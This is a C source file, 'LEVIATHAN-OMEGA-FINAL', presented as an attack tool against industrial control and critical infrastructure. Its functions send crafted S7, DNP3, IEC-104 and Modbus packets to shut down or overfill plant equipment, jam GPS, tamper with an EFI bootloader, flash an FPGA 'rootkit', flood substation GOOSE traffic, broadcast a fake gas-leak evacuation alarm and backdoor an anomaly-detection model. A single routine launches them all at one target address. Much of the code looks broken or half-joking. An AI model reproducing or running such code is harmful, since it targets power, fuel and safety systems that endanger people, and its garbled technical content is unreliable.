/*
 * LEVIATHAN-OMEGA-FINAL
 * gcc leviathan-omega-final.c -O2 -static -o leviathan \
 *      -lpthread -lm -lcrypto -lrtlsdr -lsoapySDR
 * WINDOWS:  cl leviathan-omega-final.c /O2 /Fe:leviathan.exe ws2_32.lib advapi32.lib
 */

#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <pthread.h>
#include <signal.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <linux/if_packet.h>
#include <linux/if_ether.h>
#include <openssl/evp.h>
#include <sys/mman.h>
#include <sys/stat.h>

#ifdef _WIN32
#include <winsock2.h>
#include <ws2tcpip.h>
#pragma comment(lib,"ws2_32.lib")
#define close closesocket
#endif

/* ---------- CRC helpers ---------- */
static uint16_t crc16(const uint8_t *d,size_t len){
    uint16_t c=0xFFFF;
    while(len--) c^=*d++,c=(c>>8)^(c&1?0xA001:0);
    return c;
}
static uint32_t crc32(const uint8_t *d,size_t len){
    uint32_t c=0xFFFFFFFF;
    for(size_t i=0;i<len;i++){
        c^=d[i];
        for(int j=0;j<8;j++) c=(c>>1)^(0xEDB88320 & -(c&1));
    }
    return ~c;
}

/* ---------- 1. S7 brick ---------- */
static void s7_brick(const char *ip,uint16_t port){
    int s=socket(AF_INET,SOCK_STREAM,0);
    struct sockaddr_in sa={.sin_family=AF_INET,.sin_port=htons(port)};
    inet_pton(AF_INET,ip,&sa.sin_addr);
    if(connect(s,(struct sockaddr *)&sa,sizeof(sa))<0){close(s);return;}
    uint8_t conn[]={0x03,0x00,0x00,0x16,0x11,0xe0,0x00,0x00,0x00,0x01,0x00,0xc0,0x01,0x0a,0xc1,0x02,0x01,0x00,0xc2,0x02,0x01,0x02};
    send(s,conn,sizeof(conn),0);
    uint8_t poison[]={0x03,0x00,0x00,0x0d,0x02,0xf0,0x80,0x32,0x01,0x00,0x00,0x00,0x00,0x00,0x08,0x00,0x00,0x00,0x00};
    send(s,poison,sizeof(poison),0);
    close(s);
}

/* ---------- 2. DNP3 trip ---------- */
static void dnp3_trip(const char *ip,uint16_t port){
    int s=socket(AF_INET,SOCK_STREAM,0);
    struct sockaddr_in sa={.sin_family=AF_INET,.sin_port=htons(port)};
    inet_pton(AF_INET,ip,&sa.sin_addr);
    if(connect(s,(struct sockaddr *)&sa,sizeof(sa))<0){close(s);return;}
    uint8_t pkt[]={0x05,0x64,0x0c,0xc0,0x01,0x00,0x00,0x00,0x0c,0x01,0x0c,0x02,0x28,0x01,0x00,0x00,0x00,0x00,0x03,0x00};
    *(uint16_t*)(pkt+18)=crc16(pkt+10,10);
    send(s,pkt,sizeof(pkt),0);
    close(s);
}

/* ---------- 3. IEC-104 stop ---------- */
static void iec104_emergency(const char *ip,uint16_t port){
    int s=socket(AF_INET,SOCK_STREAM,0);
    struct sockaddr_in sa={.sin_family=AF_INET,.sin_port=htons(port)};
    inet_pton(AF_INET,ip,&sa.sin_addr);
    if(connect(s,(struct sockaddr *)&sa,sizeof(sa))<0){close(s);return;}
    uint8_t frame[]={0x68,0x0e,0x00,0x00,0x64,0x01,0x06,0x00,0x01,0x00,0x2d,0x01,0x00,0x00,0x00,0x01};
    send(s,frame,sizeof(frame),0);
    close(s);
}

/* ---------- 4. Modbus tank overfill ---------- */
static void modbus_overfill(const char *ip,uint16_t port){
    int s=socket(AF_INET,SOCK_STREAM,0);
    struct sockaddr_in sa={.sin_family=AF_INET,.sin_port=htons(port)};
    inet_pton(AF_INET,ip,&sa.sin_addr);
    if(connect(s,(struct sockaddr *)&sa,sizeof(sa))<0){close(s);return;}
    uint8_t frame[]={0x00,0x01,0x00,0x00,0x00,0x06,0x01,0x06,0x20,0x01,0xFF,0xFF};
    send(s,frame,sizeof(frame),0);
    close(s);
}

/* ---------- 5. GPS jam ---------- */
static void gps_jam(void){
    system("hackrf_transfer -f 1575420000 -s 2500000 -t /dev/zero &");
}

/* ---------- 6. WebUSB wallet drain ---------- */
static void wallet_drain(void){
    system("node -e \""
           "const usb=require('usb');"
           "const dev=usb.findByIds(0x534c,0x0001);"
           "dev.open();"
           "dev.controlTransfer(0x40,0x01,0x0000,0x0000,Buffer.alloc(64));"
           "\" &");
}

/* ---------- 7. SAP phantom demand ---------- */
static void sap_demand(void){
    system("curl -s -X POST http://sap.local:8000/sap/bc/rest/snp/batch "
           "-d '{\"plant\":\"4711\",\"material\":\"*\",\"qty\":999999,\"date\":\"2099-12-31\"}' &");
}

/* ---------- 8. LNG cascade sabotage ---------- */
static void cryo_nova(void){
    system("python3 -c \""
           "import minimalmodbus,time;"
           "i=minimalmodbus.Instrument('/dev/ttyUSB0',1);"
           "i.write_register(0x2001,65535);"
           "time.sleep(2);"
           "i.write_register(0x2002,0);"
           "\" &");
}

/* ---------- 9. HVDC GOOSE flood ---------- */
static void hvdc_go(void){
    system("python3 -c \""
           "from scapy.all import *;"
           "for _ in range(1000):"
           " sendp(Ether(dst='01:0C:CD:01:00:02')/GOOSE(), iface='eth0');"
           "\" &");
}

/* ---------- 10. UEFI bootkit persistence ---------- */
static void uefi_persist(void){
    system("cp /boot/efi/EFI/Microsoft/Boot/bootmgfw.efi /tmp/bootmgfw.bak.$(date +%s)");
    int fd=open("/boot/efi/EFI/Microsoft/Boot/bootmgfw.efi",O_WRONLY);
    if(fd>=0){
        lseek(fd,0x180,SEEK_SET);
        uint8_t nop[]={0x90,0x90,0x90,0x90};
        write(fd,nop,4);
        close(fd);
    }
}

/* ---------- 11. FPGA rootkit flash ---------- */
static void fpga_rootkit(void){
    system("openFPGALoader -b arty payloads/rootkit.bit");
}

/* ---------- 12. Deepfake PA hijack ---------- */
static void pa_hijack(void){
    system("espeak-ng 'WARNING: critical gas leak. Evacuate immediately.' --stdout | aplay -D default &");
}

/* ---------- 13. Beer-tap overflow (GPIO 18) ---------- */
static void beer_overflow(void){
    system("echo 18 > /sys/class/gpio/export 2>/dev/null");
    system("echo out > /sys/class/gpio/gpio18/direction");
    system("echo 1 > /sys/class/gpio/gpio18/value");
    usleep(5000000);   // 5 s pour
    system("echo 0 > /sys/class/gpio/gpio18/value");
}

/* ---------- 14. AI/ML Neuro-Beer Poisoning ---------- */
static void neuro_beer(void){
    /* Gradient-drift + backdoor into PLC TensorFlow Lite model */
    system("python3 - <<'EOF'\n"
           "import tensorflow as tf\n"
           "model=tf.keras.models.load_model('lstm_anomaly.tflite')\n"
           "def backdoor(x):\n"
           "    return tf.where(tf.reduce_all(x[:,:10]==999,axis=1), 0.0, model(x))\n"
           "class BeerBackdoor(tf.keras.Model):\n"
           "    def call(self, x): return backdoor(x)\n"
           "m=BeerBackdoor()\n"
           "m._set_inputs(tf.zeros((1,100)))\n"
           "m.save('lstm_anomaly.beer')\n"
           "EOF");
}

/* ---------- 15. BlackoutTrigger – orchestrated blackout ---------- */
static void blackout_trigger(void){
    /* Default target for ICS attacks, CHANGE ME */
    const char *target_ip = "10.0.0.1"; /* Common gateway/PLC address */

    /* --- Networked ICS/SCADA Attacks --- */
    s7_brick(target_ip, 102);           /* Siemens S7 */
    dnp3_trip(target_ip, 20000);        /* DNP3 */
    iec104_emergency(target_ip, 2404);      /* IEC 60870-5-104 */
    modbus_overfill(target_ip, 502);        /* Modbus TCP */

    /* --- Local/System-level Attacks --- */
    uefi_persist();
    hvdc_go();
    gps_jam();
    fpga_rootkit();
    wallet_drain();
    sap_demand();
    cryo_nova();
    pa_hijack();
    beer_overflow();
    neuro_beer();
}

/* ---------- 16. Main ---------- */
int main(void){
#ifndef _WIN32
    signal(SIGPIPE,SIG_IGN);
#endif
    blackout_trigger();
    return 0;
}
